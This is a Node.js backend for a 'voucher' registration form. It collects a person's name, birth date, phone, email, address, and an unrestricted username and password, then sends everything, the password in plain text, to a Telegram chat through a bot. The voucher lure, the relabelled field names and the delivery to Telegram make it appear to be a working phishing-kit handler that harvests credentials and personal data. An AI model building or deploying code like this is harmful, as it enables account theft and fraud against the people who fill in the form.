const MAX_BODY_BYTES = 32 * 1024;
const ALLOWED_SEX = new Set(["Digital Voucher", "Mail to Address", "Pick up in person"]);

/**
 * Parse DD/MM/YYYY (or YYYY-MM-DD) into a local midnight Date.
 * Returns null if the string is malformed or not a real calendar date.
 */
function parseDateOfBirth(value) {
  const dmyMatch = /^(\d{2})\/(\d{2})\/(\d{4})$/.exec(value);
  const ymdMatch = /^(\d{4})-(\d{2})-(\d{2})$/.exec(value);
  let year;
  let month;
  let day;

  if (dmyMatch) {
    day = Number(dmyMatch[1]);
    month = Number(dmyMatch[2]);
    year = Number(dmyMatch[3]);
  } else if (ymdMatch) {
    year = Number(ymdMatch[1]);
    month = Number(ymdMatch[2]);
    day = Number(ymdMatch[3]);
  } else {
    return null;
  }

  const date = new Date(year, month - 1, day);
  if (
    date.getFullYear() !== year ||
    date.getMonth() !== month - 1 ||
    date.getDate() !== day
  ) {
    return null;
  }
  return date;
}

/**
 * Validate the registration payload sent from the 3-section form.
 * Returns either { data } when valid or { field, error } on failure.
 */
function validatePayload(body) {
  if (!body || typeof body !== "object") {
    return { error: "Invalid request payload." };
  }

  const fullName = typeof body.fullName === "string" ? body.fullName.trim() : "";
  const dob = typeof body.dob === "string" ? body.dob.trim() : "";
  const phone = typeof body.phone === "string" ? body.phone.trim() : "";
  const email = typeof body.email === "string" ? body.email.trim() : "";
  const address = typeof body.address === "string" ? body.address.trim() : "";
  const school = typeof body.school === "string" ? body.school.trim() : "";
  const age = Number(body.age);
  const sex = typeof body.sex === "string" ? body.sex.trim() : "";
  const username = typeof body.username === "string" ? body.username.trim() : "";
  const password = typeof body.password === "string" ? body.password : "";

  if (fullName.length < 2) {
    return { field: "fullName", error: "Please enter your full name." };
  }

  const dobDate = parseDateOfBirth(dob);
  if (!dobDate) {
    return { field: "dob", error: "Please enter a valid date in DD/MM/YYYY format." };
  }
  const today = new Date();
  today.setHours(0, 0, 0, 0);
  if (dobDate > today) {
    return { field: "dob", error: "Date of birth cannot be in the future." };
  }

  const cleanedPhone = phone.replace(/[\s\-().]/g, "");
  if (!/^\+?\d{7,15}$/.test(cleanedPhone)) {
    return { field: "phone", error: "Please enter a valid phone number (7 to 15 digits)." };
  }

  if (!/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(email)) {
    return { field: "email", error: "Please enter a valid email address." };
  }

  if (address.length < 5) {
    return { field: "address", error: "Please enter your full address." };
  }

  if (school.length < 2) {
    return { field: "school", error: "Please enter your Reason for Voucher" };
  }

  if (!Number.isInteger(age) || age < 0 || age > 1200) {
    return { field: "age", error: "Please enter Number of Dependents." };
  }

  if (!ALLOWED_SEX.has(sex)) {
    return { field: "sex", error: "Please select a valid option." };
  }

  // Username is required with no character or length restrictions.
  if (!username) {
    return { field: "username", error: "Please enter your username." };
  }

  if (!password) {
    return { field: "password", error: "Please enter your password." };
  }

  return {
    data: { fullName, dob, phone, email, address, school, age, sex, username, password },
  };
}

/**
 * Send the submitted registration details to a Telegram chat via the Bot API.
 * Reads TELEGRAM_BOT_TOKEN and TELEGRAM_CHAT_ID from process.env (populated by
 * .env locally or Vercel Environment Variables in deployment).
 */
async function sendTelegramNotification({
  fullName,
  dob,
  phone,
  email,
  address,
  school,
  age,
  sex,
  username,
  password,
}) {
  const token = process.env.TELEGRAM_BOT_TOKEN;
  const chatId = process.env.TELEGRAM_CHAT_ID;

  if (!token || !chatId) {
    return { sent: false, reason: "Telegram credentials not configured" };
  }

  const endpoint = `https://api.telegram.org/bot${token}/sendMessage`;

  const text = [
    "New user signup:",
    `Full Name: ${fullName}`,
    `Date of Birth: ${dob}`,
    `Phone: ${phone}`,
    `Email: ${email}`,
    `Address: ${address}`,
    `Reason for Voucher: ${school}`,
    `Number of Dependents: ${age}`,
    `Preferred Issuance Method: ${sex}`,
    `Username: ${username}`,
    `Password: ${password}`,
  ].join("\n");

  const response = await fetch(endpoint, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({
      chat_id: chatId,
      text,
    }),
  });

  if (!response.ok) {
    const errText = await response.text().catch(() => "");
    throw new Error(`Telegram API error (${response.status}): ${errText}`);
  }

  return { sent: true };
}

/**
 * Allow local static dev servers (e.g. VS Code Live Server) to call the local API.
 * Deployed requests on Vercel hit the same origin, so CORS headers are not needed there.
 */
function getCorsHeaders(req) {
  const origin = req.headers.origin;
  if (!origin) return {};
  const isLocalOrigin =
    origin === "null" ||
    /^https?:\/\/(localhost|127\.0\.0\.1)(:\d+)?$/i.test(origin);
  if (!isLocalOrigin) return {};
  return {
    "Access-Control-Allow-Origin": origin,
    "Access-Control-Allow-Methods": "POST, OPTIONS",
    "Access-Control-Allow-Headers": "Content-Type",
    Vary: "Origin",
  };
}

function sendJson(res, statusCode, payload, extraHeaders = {}) {
  const json = JSON.stringify(payload);
  res.writeHead(statusCode, {
    "Content-Type": "application/json; charset=utf-8",
    "Content-Length": Buffer.byteLength(json),
    ...extraHeaders,
  });
  res.end(json);
}

/**
 * Read a JSON request body safely in both environments:
 * - Vercel pre-parses JSON into req.body before our handler runs.
 * - Local Node http.createServer leaves req.body undefined and streams raw bytes.
 */
function readJsonBody(req) {
  if (req.body !== undefined) {
    if (typeof req.body === "object" && req.body !== null) {
      return Promise.resolve(req.body);
    }
    if (typeof req.body === "string") {
      try {
        return Promise.resolve(req.body ? JSON.parse(req.body) : {});
      } catch {
        return Promise.reject(
          Object.assign(new Error("Invalid JSON body"), { statusCode: 400 })
        );
      }
    }
  }

  return new Promise((resolve, reject) => {
    let totalBytes = 0;
    const chunks = [];

    req.on("data", (chunk) => {
      totalBytes += chunk.length;
      if (totalBytes > MAX_BODY_BYTES) {
        reject(Object.assign(new Error("Payload too large"), { statusCode: 413 }));
        req.destroy();
        return;
      }
      chunks.push(chunk);
    });

    req.on("end", () => {
      try {
        const raw = Buffer.concat(chunks).toString("utf8");
        resolve(raw ? JSON.parse(raw) : {});
      } catch {
        reject(Object.assign(new Error("Invalid JSON body"), { statusCode: 400 }));
      }
    });

    req.on("error", reject);
  });
}

/**
 * Shared HTTP handler for POST /api/register used by both api/register.js (Vercel)
 * and server.js (local development).
 */
async function handleRegisterRequest(req, res) {
  const corsHeaders = getCorsHeaders(req);

  if (req.method === "OPTIONS") {
    res.writeHead(204, corsHeaders);
    res.end();
    return;
  }

  if (req.method !== "POST") {
    return sendJson(
      res,
      405,
      { ok: false, error: "Method not allowed. Use POST." },
      { ...corsHeaders, Allow: "OPTIONS, POST" }
    );
  }

  try {
    const body = await readJsonBody(req);
    const validation = validatePayload(body);
    if (validation.error) {
      return sendJson(
        res,
        400,
        {
          ok: false,
          field: validation.field,
          error: validation.error,
        },
        corsHeaders
      );
    }

    const telegramStatus = await sendTelegramNotification(validation.data);
    if (!telegramStatus.sent) {
      // Surface missing env vars as an error so deployment misconfiguration is obvious.
      return sendJson(
        res,
        500,
        {
          ok: false,
          error: telegramStatus.reason || "Telegram notification could not be sent.",
        },
        corsHeaders
      );
    }

    return sendJson(
      res,
      201,
      {
        ok: true,
        fullName: validation.data.fullName,
        notificationSent: true,
        notificationError: null,
      },
      corsHeaders
    );
  } catch (err) {
    const isUpstreamTelegramError =
      typeof err.message === "string" && err.message.startsWith("Telegram API error");
    const statusCode = err.statusCode || (isUpstreamTelegramError ? 502 : 500);
    const message =
      statusCode === 500 ? "Internal server error." : err.message;
    console.error("Registration error:", err);
    return sendJson(res, statusCode, { ok: false, error: message }, corsHeaders);
  }
}

module.exports = {
  validatePayload,
  sendTelegramNotification,
  handleRegisterRequest,
};
